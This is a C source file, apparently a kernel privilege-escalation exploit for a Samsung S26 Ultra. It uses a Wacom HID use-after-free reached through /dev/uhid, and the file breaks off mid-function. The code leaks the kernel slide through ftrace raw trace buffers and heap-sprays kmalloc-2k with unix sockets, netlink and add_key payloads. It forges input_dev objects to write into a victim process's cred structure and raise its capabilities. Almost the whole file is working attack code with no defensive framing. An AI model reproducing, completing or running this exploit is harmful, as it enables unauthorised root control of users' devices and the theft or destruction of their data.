/*
 * SM-S948U (S26 Ultra, 6.12.69) S4a: in-window bprm->cred patch with the
 * CVE-2026-99491 wacom HID write.
 *
 *  - slide: raw ftrace call_site (input_allocate_device's kmalloc 1592)
 *  - window: kcmp KCMP_VM hold (hold.c), victim frozen in exec_mmap
 *  - cred:   last kmem_cache_alloc(0xb8) by the victim at
 *            prepare_creds+0x2c
 *  - write:  99491 fake input_dev; zero word (evbit 0x21, no switch
 *            event) or fixed word (evbit 0x20, switch event only, the
 *            SYN gate rejects EV_SYN so input_pass_values is never hit)
 *
 * caps: cred+0x3e/+0x42/+0x46 -> cap_effective=0x0005000e0005000e,
 *       cap_bset=0xe
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/netlink.h>
#include <linux/uhid.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define WACOM_VID 0x056a
#define TR "/sys/kernel/tracing"
#define PAGE 4096UL
#define BUF_BYTES (16UL << 20)
#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24
/* Snapdragon S26 Ultra has 8 cores. Exynos 2600 has 10, and a kmalloc
 * freelist is per-CPU, so a hard cap of 8 never refills the CPU that
 * freed the input_dev. */
#define CVE_CPU_CAP 32

static int g_oncpu[CVE_CPU_CAP];
static int g_nonline;
static int g_reclaim_cpu = -1;

static void cpus_ensure(void)
{
    cpu_set_t allow;

    if (g_nonline > 0)
        return;
    if (sched_getaffinity(0, sizeof(allow), &allow) != 0) {
        for (int c = 0; c < 8; c++)
            g_oncpu[g_nonline++] = c;
        return;
    }
    for (int c = 0; c < CPU_SETSIZE && g_nonline < CVE_CPU_CAP; c++) {
        if (CPU_ISSET(c, &allow))
            g_oncpu[g_nonline++] = c;
    }
    if (g_nonline == 0) {
        for (int c = 0; c < 8; c++)
            g_oncpu[g_nonline++] = c;
    }
}

/* Pin before the input_dev is allocated. SLUB only fast-frees onto the
 * CPU that allocates, so pinning at destroy left the object on another
 * core while the spray filled CPU 0. Eight-core phones are not pinned. */
static int pin_reclaim(cpu_set_t *saved)
{
    cpu_set_t one;

    cpus_ensure();
    if (g_nonline <= 8)
        return -1;
    if (sched_getaffinity(0, sizeof(*saved), saved) != 0)
        return -1;
    if (g_reclaim_cpu < 0)
        g_reclaim_cpu = g_oncpu[g_nonline - 1];
    CPU_ZERO(&one);
    CPU_SET(g_reclaim_cpu, &one);
    if (sched_setaffinity(0, sizeof(one), &one) != 0)
        return -1;
    /* Stay on that CPU across the free and the add_key. FIFO is optional. */
    {
        struct sched_param sp;

        memset(&sp, 0, sizeof(sp));
        sp.sched_priority = 1;
        if (sched_setscheduler(0, SCHED_FIFO, &sp) == 0)
            printf("[ch] reclaim sched fifo cpu %d\n", g_reclaim_cpu);
        else
            printf("[ch] reclaim sched fifo unavailable errno=%d\n", errno);
    }
    return 0;
}

static void unpin_reclaim(const cpu_set_t *saved)
{
    sched_setaffinity(0, sizeof(*saved), saved);
}

/* Derived by poc/99491/derive_s26u.py from out/s26ultra. */
#include "s26u_runtime.h"

#define SIGNAL_REQ    SIGNAL_STRUCT_SIZE

#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

pid_t hold_fork_parker(void);
void hold_go_parker(void);
int hold_wait_parked(pid_t p, int ms);
int hold_install(pid_t v, pid_t p);
void hold_release(void);
void hold_kill_parker(void);
const char *hold_last_wchan(void);
void proc_wchan_copy(pid_t p, char *out, size_t cap);

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

static void wr(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);

    if (fd >= 0) {
        (void)!write(fd, s, strlen(s));
        close(fd);
    }
}

static int read_int_file(const char *path)
{
    char v[64];
    int fd = open(path, O_RDONLY | O_CLOEXEC), r;

    if (fd < 0)
        return -9999;
    r = (int)read(fd, v, sizeof(v) - 1);
    close(fd);
    if (r <= 0)
        return -9999;
    v[r] = 0;
    return atoi(v);
}

static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;

    memcpy(&v, b + o, 8);
    return v;
}

static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;

    memcpy(&v, b + o, 4);
    return v;
}

/* ---- uhid ---------------------------------------------------------- */

static int uhid_open(void)
{
    return open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen)
{
    static struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys,
                sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_destroy(int fd)
{
    struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_input_raw(int fd, const unsigned char *data, size_t n)
{
    static struct uhid_event ev;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms)
{
    struct uhid_event ev, rep;

    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));

        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

/* ---- spray --------------------------------------------------------- */

static int spray_fd[SPRAY_PAIRS][2];

/* Unix skb heads are allocated GFP_KERNEL_ACCOUNT, so they come from
 * kmalloc-cg-* when memcg kmem is enabled. input_allocate_device() is
 * plain GFP_KERNEL (kmalloc-2k). Netlink USERSOCK alloc_skb() is also
 * GFP_KERNEL, and a 1664-byte head still rounds to kmalloc-2k with the
 * payload at offset 0. Only phones with more than 8 cpus use it; the
 * 8-core spray stays the unix even-split. */
#define NL_SPRAY_FDS 32

static int nl_fd[NL_SPRAY_FDS];
static struct sockaddr_nl nl_dst[NL_SPRAY_FDS];
static int nl_ready;
static int nl_cursor;
static int nl_warned;
static int nl_rcvbuf;

static void nl_close_all(void)
{
    for (int i = 0; i < NL_SPRAY_FDS; i++) {
        if (nl_fd[i] >= 0)
            close(nl_fd[i]);
        nl_fd[i] = -1;
    }
    nl_ready = 0;
}

static int nl_setup(void)
{
    int bufsz = 8 << 20;

    nl_close_all();
    for (int i = 0; i < NL_SPRAY_FDS; i++) {
        struct sockaddr_nl addr;
        socklen_t alen = sizeof(addr);
        int fd = socket(AF_NETLINK, SOCK_DGRAM | SOCK_CLOEXEC, NETLINK_USERSOCK);
        int got = 0;
        socklen_t glen = sizeof(got);

        if (fd < 0)
            goto fail;
        setsockopt(fd, SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof(bufsz));
        setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
        memset(&addr, 0, sizeof(addr));
        addr.nl_family = AF_NETLINK;
        if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
            close(fd);
            goto fail;
        }
        memset(&addr, 0, sizeof(addr));
        if (getsockname(fd, (struct sockaddr *)&addr, &alen) != 0 ||
            addr.nl_pid == 0) {
            close(fd);
            goto fail;
        }
        if (i == 0 &&
            getsockopt(fd, SOL_SOCKET, SO_RCVBUF, &got, &glen) == 0)
            nl_rcvbuf = got;
        nl_fd[i] = fd;
        nl_dst[i] = addr;
    }
    nl_ready = 1;
    nl_cursor = 0;
    nl_warned = 0;
    return 0;
fail:
    nl_close_all();
    return -1;
}

static void nl_drain(void)
{
    static unsigned char tmp[65536];

    if (!nl_ready)
        return;
    for (int i = 0; i < NL_SPRAY_FDS; i++) {
        if (nl_fd[i] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(nl_fd[i], tmp, sizeof(tmp), MSG_DONTWAIT);

            if (n <= 0)
                break;
        }
    }
}

static int nl_send_one(const unsigned char *buf)
{
    int i = nl_cursor++ % NL_SPRAY_FDS;
    ssize_t n = sendto(nl_fd[i], buf, SPRAY_LEN, MSG_DONTWAIT | MSG_NOSIGNAL,
                       (struct sockaddr *)&nl_dst[i], sizeof(nl_dst[i]));

    return n == (ssize_t)SPRAY_LEN ? 0 : -1;
}

/* Best-effort. A short send must not abort the unix spray. */
static void nl_fire(int cpu, long count, const unsigned char *buf)
{
    cpu_set_t one;
    long sent = 0;

    if (!nl_ready || count <= 0)
        return;
    CPU_ZERO(&one);
    CPU_SET(cpu, &one);
    if (sched_setaffinity(0, sizeof(one), &one) != 0)
        return;
    for (long k = 0; k < count; k++) {
        if (nl_send_one(buf) != 0) {
            if (!nl_warned) {
                printf("[ch] netlink spray short sent=%ld want=%ld errno=%d\n",
                       sent, count, errno);
                nl_warned = 1;
            }
            return;
        }
        sent++;
    }
}

/* add_key copies the user buffer with kvmalloc(datalen) and then
 * user_preparse does kmalloc(24+datalen), both GFP_KERNEL kmalloc-2k when
 * datalen is 1520. The copy is freed before the syscall returns, so it
 * only bounces the freshest object. The payload is the second alloc and
 * is what we keep. Unix skbs are GFP_KERNEL_ACCOUNT. This shell cannot
 * create NETLINK_USERSOCK. 8-core phones never call this.
 *
 * After the touch input_dev is freed it is the freelist head. One sacrificial
 * add_key bounces it and holds some other object. Revoking that pushes the
 * other object in front, and the next payload alloc is the input_dev. */
#ifndef __NR_add_key
#define __NR_add_key 217
#endif
#ifndef __NR_keyctl
#define __NR_keyctl 219
#endif
#define KEYCTL_REVOKE 3
#define KEY_HDR 24
#define KEY_PAYLEN 1520

static int key_serial;
static int key_warned;
static int key_hold;
static int key_anchor = -1;
static int key_ring = -3; /* KEY_SPEC_SESSION_KEYRING */
static int key_ring_errno;
static int key_ready;
static int key_retarget_logged;

static void key_wait_rcu(void)
{
    long end = now_ms() + 50;

    /* Stay on this CPU until the payload's RCU callback has run. */
    while (now_ms() < end)
        __asm__ __volatile__("" ::: "memory");
}

static void key_fill(unsigned char *payload, const unsigned char *unix_buf)
{
    memset(payload, 0, KEY_PAYLEN);
    memcpy(payload + (DEV_EVBIT - KEY_HDR), unix_buf + DEV_EVBIT, 8);
    memcpy(payload + (DEV_SWBIT - KEY_HDR), unix_buf + DEV_SWBIT, 8);
    memcpy(payload + (DEV_SWSTATE - KEY_HDR), unix_buf + DEV_SWSTATE, 8);
    memcpy(payload + (DEV_NUM - KEY_HDR), unix_buf + DEV_NUM, 4);
    memcpy(payload + (DEV_MAX - KEY_HDR), unix_buf + DEV_MAX, 4);
    memcpy(payload + (DEV_VALS - KEY_HDR), unix_buf + DEV_VALS, 8);
}

static long key_once(const void *data, size_t len)
{
    char name[32];

    snprintf(name, sizeof(name), "u%d", key_serial++);
    errno = 0;
    return syscall(__NR_add_key, "user", name, data, len, key_ring);
}

static void key_revoke_id(int id)
{
    if (id >= 0)
        syscall(__NR_keyctl, KEYCTL_REVOKE, id);
}

/* Find a keyring with a tiny key so the real spray does not retry. A
 * 1-byte payload is not kmalloc-2k. */
static void key_prepare(void)
{
    static const int rings[] = { -3, -4, -2, -1, -5 };
    char byte = 0;

    if (g_nonline <= 8 || key_ready)
        return;
    key_ready = 1;
    key_ring_errno = EACCES;
    for (int r = 0; r < 5; r++) {
        long id;

        key_ring = rings[r];
        id = key_once(&byte, 1);
        if (id >= 0) {
            key_ring_errno = 0;
            key_revoke_id((int)id);
            printf("[ch] key ring=%d\n", key_ring);
            return;
        }
        key_ring_errno = errno ? errno : EACCES;
    }
    printf("[ch] key ring unavailable errno=%d\n", key_ring_errno);
}

static void key_drop(void)
{
    int id;

    if (key_hold)
        return;
    id = key_anchor;
    key_anchor = -1;
    if (id < 0)
        return;
    key_revoke_id(id);
    /* Payload is freed from RCU. It must not still be the freelist head
     * when the next touch input_dev is freed. No anchor on the 8-core path. */
    key_wait_rcu();
}

/* HEAD is the freed input_dev. Bounce it, free a different kmalloc-2k in
 * front of it, then hold it with the second payload. */
static int key_capture(const unsigned char *unix_buf)
{
    static unsigned char scratch[KEY_PAYLEN];
    static unsigned char payload[KEY_PAYLEN];
    long waste = -1, id = -1;
    int err = 0;

    if (key_ring_errno)
        err = key_ring_errno;
    else {
        memset(scratch, 0, sizeof(scratch));
        waste = key_once(scratch, KEY_PAYLEN);
        if (waste < 0)
            err = errno;
        else {
            key_revoke_id((int)waste);
            key_wait_rcu();
            key_fill(payload, unix_buf);
            id = key_once(payload, KEY_PAYLEN);
            if (id < 0)
                err = errno;
            else
                key_anchor = (int)id;
        }
    }
    if (!key_warned) {
        printf("[ch] key spray planted=%d budget=1 maxbytes=0 ring=%d errno=%d anchor=%d\n",
               key_anchor >= 0, key_ring, err, key_anchor);
        key_warned = 1;
        /* Stop before the unix flood overwrites the kfree/reuse records. */
        wr(TR "/tracing_on", "0");
    }
    return key_anchor >= 0 ? 0 : -1;
}

/* Anchor currently holds the dangling input_dev. Put a fresh payload there. */
static int key_retarget(const unsigned char *unix_buf)
{
    static unsigned char scratch[KEY_PAYLEN];
    static unsigned char payload[KEY_PAYLEN];
    int old = key_anchor;
    long waste = -1, id = -1;
    int err = 0;

    key_anchor = -1;
    key_revoke_id(old);
    key_wait_rcu();
    memset(scratch, 0, sizeof(scratch));
    waste = key_once(scratch, KEY_PAYLEN);
    if (waste < 0) {
        err = errno;
        goto out;
    }
    key_revoke_id((int)waste);
    key_wait_rcu();
    key_fill(payload, unix_buf);
    id = key_once(payload, KEY_PAYLEN);
    if (id < 0) {
        err = errno;
        goto out;
    }
    key_anchor = (int)id;
out:
    if (!key_retarget_logged || key_anchor < 0) {
        printf("[ch] key retarget anchor=%d errno=%d\n", key_anchor, err);
        key_retarget_logged = 1;
    }
    return key_anchor >= 0 ? 0 : -1;
}

static void key_plant(const unsigned char *unix_buf)
{
    if (g_nonline <= 8)
        return;
    if ((int)DEV_EVBIT < KEY_HDR || (int)DEV_VALS + 8 > KEY_HDR + KEY_PAYLEN)
        return;
    if (key_hold && key_anchor >= 0) {
        key_retarget(unix_buf);
        return;
    }
}

static int spray_setup(void)
{
    int rcv = 1048576;

    for (int p = 0; p < SPRAY_PAIRS; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0)
            return -1;
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv,
                       sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv,
                       sizeof(rcv));
        }
    }
    return 0;
}

static void spray_drain(void)
{
    static unsigned char tmp[65536];

    /* Drop the previous GFP_KERNEL payloads before the next plant.
     * No keys yet on the 8-core path, so this does not sleep there. */
    key_drop();
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][1] < 0)
            continue;
        for (;;) {
            ssize_t n = recv(spray_fd[p][1], tmp, sizeof(tmp), MSG_DONTWAIT);

            if (n <= 0)
                break;
        }
    }
    nl_drain();
}

static int spray_on_cpu(int cpu, long count, long *done, const unsigned char *buf)
{
    cpu_set_t one;

    if (count <= 0)
        return 0;
    CPU_ZERO(&one);
    CPU_SET(cpu, &one);
    if (sched_setaffinity(0, sizeof(one), &one) != 0)
        return -1;
    for (long k = 0; k < count; k++) {
        int p = (int)((*done + k) % SPRAY_PAIRS);

        if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN)
            return -1;
    }
    *done += count;
    return 0;
}

static int spray_fire(long n, const unsigned char *buf)
{
    cpu_set_t saved;
    int ids[CVE_CPU_CAP];
    int ncpu = 0;
    long done = 0;

    if (n <= 0)
        return 0;
    cpus_ensure();
    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    for (int c = 0; c < CPU_SETSIZE && ncpu < CVE_CPU_CAP; c++) {
        if (CPU_ISSET(c, &saved))
            ids[ncpu++] = c;
    }
    if (ncpu == 0)
        return -1;
    /* Pinned to one core on a larger phone: the whole spray belongs on
     * that core, and the other cores still get a share in case SLUB took
     * the slow path. An 8-core affinity keeps the even split. */
    if (ncpu == 1 && g_nonline > ncpu) {
        long share = n / 8;

        /* GFP_KERNEL kmalloc-2k first, while this CPU's freelist still
         * has the input_dev. Unix stays as the accounted-cache path. */
        nl_fire(ids[0], n, buf);
        if (spray_on_cpu(ids[0], n, &done, buf) != 0) {
            sched_setaffinity(0, sizeof(saved), &saved);
            return -1;
        }
        for (int i = 0; i < g_nonline && share > 0; i++) {
            if (g_oncpu[i] == ids[0])
                continue;
            if (spray_on_cpu(g_oncpu[i], share, &done, buf) != 0) {
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
        sched_setaffinity(0, sizeof(saved), &saved);
        return 0;
    }
    for (int i = 0; i < ncpu; i++) {
        long count = n / ncpu + (i < (n % ncpu) ? 1 : 0);

        if (spray_on_cpu(ids[i], count, &done, buf) != 0) {
            sched_setaffinity(0, sizeof(saved), &saved);
            return -1;
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return done == n ? 0 : -1;
}

static int spray_spread(long n, long ms, const unsigned char *buf)
{
    const long chunk = 256;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;

    /* Before the unix writes, so a just-freed input_dev is still the
     * first GFP_KERNEL slot. No-op on 8-core phones. */
    key_plant(buf);
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;

        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}

/* zero word: evbit has EV_SYN, switch state == value -> only SYN stored */
static void build_zero(unsigned char *buf, unsigned long long target, int value)
{
    uint64_t evbit = 0x21;
    uint64_t swbit = 1ULL << 14;
    uint64_t swstate = value ? (1ULL << 14) : 0;
    uint32_t num = 0, max = 0x1000;

    memset(buf, 0, SPRAY_LEN);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    memcpy(buf + DEV_SWSTATE, &swstate, 8);
    memcpy(buf + DEV_NUM, &num, 4);
    memcpy(buf + DEV_MAX, &max, 4);
    memcpy(buf + DEV_VALS, &target, 8);
}

/* fixed word: evbit lacks EV_SYN, switch state != value -> switch stored,
 * input_sync's EV_SYN is gated out, so input_pass_values never runs */
static void build_fixed(unsigned char *buf, unsigned long long target, int value)
{
    uint64_t evbit = 0x20;
    uint64_t swbit = 1ULL << 14;
    uint64_t swstate = value ? 0 : (1ULL << 14);
    uint32_t num = 0, max = 0x1000;

    memset(buf, 0, SPRAY_LEN);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    memcpy(buf + DEV_SWSTATE, &swstate, 8);
    memcpy(buf + DEV_NUM, &num, 4);
    memcpy(buf + DEV_MAX, &max, 4);
    memcpy(buf + DEV_VALS, &target, 8);
}

/* ---- raw trace ----------------------------------------------------- */

static void trace_events_on(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/buffer_size_kb", "16384");
    wr(TR "/events/kmem/rss_stat/trigger", "\n");
    wr(TR "/events/kmem/rss_stat/trigger", "enable_event:kmem:kmalloc\n");
    wr(TR "/events/kmem/rss_stat/trigger",
       "enable_event:kmem:kmem_cache_alloc\n");
    wr(TR "/events/kmem/rss_stat/trigger", "enable_event:kmem:kfree\n");
    wr(TR "/events/kmem/rss_stat/trigger",
       "enable_event:kmem:kmem_cache_free\n");
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    int fd;

    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (tot < cap) {
        ssize_t n = read(fd, buf + tot, cap - tot);

        if (n <= 0)
            break;
        tot += (size_t)n;
    }
    close(fd);
    return (long)tot;
}

static void trace_clear(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    for (int c_i = 0; c_i < g_nonline; c_i++) {
        int c = g_oncpu[c_i];
        unsigned char tmp[65536];
        while (read_cpu(c, tmp, sizeof(tmp)) > 0)
            ;
    }
}

/* iterate raw records; cb returns 1 to keep scanning */
typedef void (*rec_fn)(const unsigned char *p, size_t total, void *ctx);

static void trace_scan(const unsigned char *raw, long n, rec_fn fn, void *ctx)
{
    for (long base = 0; base + (long)PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(raw, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > (size_t)base + PAGE)
            end = (size_t)base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(raw, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + u32(raw, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(raw, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            if (data && total >= 32) {
                size_t p = o + (tl == 0 ? 8 : 4);

                if (p + 40 <= end)
                    fn(raw + p, total, ctx);
            }
            if (total < 4)
                break;
            o += total;
        }
    }
}

/* trace_scan() drops kfree records (they are shorter than 32 bytes). */
static void trace_scan_min(const unsigned char *raw, long n, size_t min_total,
                           rec_fn fn, void *ctx)
{
    for (long base = 0; base + (long)PAGE <= n; base += PAGE) {
        unsigned long long commit = u64(raw, base + 8);
        size_t o = base + 16, end = base + 16 + commit;

        if (end > (size_t)base + PAGE)
            end = (size_t)base + PAGE;
        while (o + 4 <= end) {
            unsigned hdr = u32(raw, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;

            if (tl == 29) {
                if (!td)
                    break;
                total = 4 + u32(raw, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                total = 4 + u32(raw, o + 4);
                data = 1;
            } else {
                total = 4 + tl * 4;
                data = 1;
            }
            if (data && total >= min_total) {
                size_t p = o + (tl == 0 ? 8 : 4);
                size_t need = total >= 40 ? 40 : min_total;

                if (p + need <= end)
                    fn(raw + p, total, ctx);
            }
            if (total < 4)
                break;
            o += total;
        }
    }
}

struct slide_ctx {
    unsigned long long site;
    int hits;
};

static void slide_cb(const unsigned char *p, size_t total, void *ctx)
{
    struct slide_ctx *c = ctx;

    (void)total;
    if (u64(p, 24) == 1592 && u64(p, 32) == 2048) {
        c->site = u64(p, 8);
        c->hits++;
    }
}

static unsigned long long leak_slide(int *ok)
{
    unsigned char *raw = malloc(BUF_BYTES);
    struct slide_ctx c = { 0, 0 };
    int ft, fp;
    unsigned long long slide = 0;

    *ok = 0;
    if (!raw)
        return 0;
    trace_events_on();
    trace_clear();
    ft = uhid_open();
    fp = uhid_open();
    if (ft < 0 || fp < 0) {
        if (ft >= 0)
            close(ft);
        if (fp >= 0)
            close(fp);
        free(raw);
        return 0;
    }
    wr(TR "/tracing_on", "1");
    uhid_create(ft, "leak-touch", "pleak/touch", 0x1101,
                rdesc_touch, sizeof(rdesc_touch));
    pump_until_start(ft, now_ms() + 2000);
    uhid_create(fp, "leak-pad", "pleak/pad", 0x1102,
                rdesc_pad, sizeof(rdesc_pad));
    pump_until_start(fp, now_ms() + 2000);
    usleep(300000);
    wr(TR "/tracing_on", "0");
    for (int c2_i = 0; c2_i < g_nonline; c2_i++) {
        int c2 = g_oncpu[c2_i];
        long n = read_cpu(c2, raw, BUF_BYTES);

        if (n > 0)
            trace_scan(raw, n, slide_cb, &c);
    }
    uhid_destroy(ft);
    close(ft);
    uhid_destroy(fp);
    close(fp);
    if (c.hits > 0) {
        slide = c.site - SITE_SLIDE_INPUT;
        *ok = (slide >= 0 && (slide & 0xffff) == 0);
    }
    printf("[ch] slide hits=%d site=%#llx slide=%#llx ok=%d\n", c.hits,
           c.site, slide, *ok);
    free(raw);
    return slide;
}

/* find the victim's last prepare_creds cred allocation in the raw ring */
struct cred_ctx {
    int pid;
    unsigned long long site;
    unsigned long long cred;
};

static int g_dumpcred;
static unsigned long long g_ftA;
static unsigned long long g_ftCand[4];
static int g_ftN;

struct reclaim_probe {
    int freed;
    int hit;
    int devs;
    unsigned long long req;
    unsigned long long alloc;
    unsigned long long site;
    unsigned long long last;
    int kmalloc_recs;
    int kfree_recs;
};

static void reclaim_probe_cb(const unsigned char *p, size_t total, void *ctx)
{
    struct reclaim_probe *c = ctx;
    unsigned long long ptr = u64(p, 16);

    if (total >= 40) {
        c->kmalloc_recs++;
        if (u64(p, 24) == 1592 && u64(p, 32) == 2048 &&
            (ptr >> 48) == 0xffffULL) {
            c->last = ptr;
            c->devs++;
        } else if (c->last && ptr == c->last) {
            c->hit++;
            c->req = u64(p, 24);
            c->alloc = u64(p, 32);
            c->site = u64(p, 8);
        }
    } else {
        c->kfree_recs++;
        if (c->last && ptr == c->last)
            c->freed++;
    }
}

static void cred_cb(const unsigned char *p, size_t total, void *ctx)
{
    struct cred_ctx *c = ctx;

    (void)total;
    if (g_dumpcred && u32(p, 4) == (unsigned)c->pid) {
        printf("[cd] site=%#llx req=%llu alloc=%llu ptr=%#llx",
               u64(p, 8), u64(p, 24), u64(p, 32), u64(p, 16));
        puts("");
    }
    if (u32(p, 4) != (unsigned)c->pid)
        return;
    if (u64(p, 8) != c->site)
        return;
    if (u64(p, 24) != 0xb8ULL || u64(p, 32) != 0xc0ULL)
        return;
    if ((u64(p, 16) >> 48) != 0xffffULL)
        return;
    c->cred = u64(p, 16);
}

static unsigned long long find_cred(int pid, unsigned long long slide)
{
    unsigned char *raw = malloc(BUF_BYTES);
    struct cred_ctx c = { pid, SITE_CRED + slide, 0 };

    if (!raw)
        return 0;
    g_dumpcred = getenv("DUMPCRED") != NULL;
    wr(TR "/tracing_on", "0");
    for (int cpu_i = 0; cpu_i < g_nonline; cpu_i++) {
        int cpu = g_oncpu[cpu_i];
        long n = read_cpu(cpu, raw, BUF_BYTES);

        if (n > 0)
            trace_scan(raw, n, cred_cb, &c);
    }
    free(raw);
    return c.cred;
}

/* ---- uhid pair + learn --------------------------------------------- */

static int find_touch_event(char *out, size_t cap, const char *needle)
{
    char name[64], phys[64];

    for (int i = 0; i < 32; i++) {
        char path[32];
        int fd;

        snprintf(path, sizeof(path), "/dev/input/event%d", i);
        fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (fd < 0)
            continue;
        name[0] = phys[0] = 0;
        ioctl(fd, EVIOCGNAME(sizeof(name) - 1), name);
        ioctl(fd, EVIOCGPHYS(sizeof(phys) - 1), phys);
